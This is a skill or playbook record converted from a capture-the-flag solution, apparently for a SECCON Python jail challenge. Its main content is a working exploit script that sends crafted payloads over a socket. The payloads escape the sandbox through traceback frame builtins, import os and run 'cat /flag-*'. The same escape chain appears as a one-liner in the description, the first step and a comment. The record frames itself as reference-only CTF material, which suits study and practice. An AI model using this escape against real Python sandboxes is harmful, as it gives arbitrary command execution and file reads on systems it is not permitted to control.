---
id: script-solution-375138
name: solution
description: ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")
category: misc
triggers: [solution, miscellaneous]
tools: []
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-1ac48c02b87a
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solution

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-1ac48c02b87a.json` (`TECH-70D7B32F64AB1030`)
**Source validation:** `imported`

## When to use

- solution
- miscellaneous

## Steps

### 1. Review the documented script

ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")

**Expected:** The script's inputs and assumptions match the target.

### 2. solution

Run the documented solution script with challenge-specific values.

```python
import ptrlib
import os

io = ptrlib.Socket(
    os.getenv("SECCON_HOST", "localhost"),
    int(os.getenv("SECCON_PORT", 5000)),
)
io.debug = True

io.sendlineafter(
    "jail> ",
    r"""
    "{0\x2e__class__\x2e__base__\x2e__getattribute__\x2ex}".format([])
    """.strip(),
)

# ex.__traceback__.tb_frame.f_builtins["__import__"]("os").system("cat /f*")

io.sendlineafter(
    "jail> ",
    """
    [f := ex.obj] and
    [o := ex] and
    [
        [
            [[k := "__traceback__"] and [g := f]] if i == 0 else
            [[k := "tb_frame"] and [g := f]] if i == 1 else
            [[k := "f_builtins"] and [g := f]] if i == 2 else
            [[g := o["__import__"]] and [o := "os"]] if i == 3 else
            [[k := "system"] and [g := f]] if i == 4 else
            [[k := "x"] and [g := f]]
        ] and [o := g(o, k)]
        for i in {0} | {1} | {2} | {3} | {4} | {5}
    ]
    """.strip().replace(
        "\n", " "
    ),
)

io.sendlineafter(
    "jail> ",
    """
    ex.obj("cat /flag-*")
    """.strip(),
)

print(io.recvline().decode().strip())
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`SECCON_HOST`, `SECCON_PORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
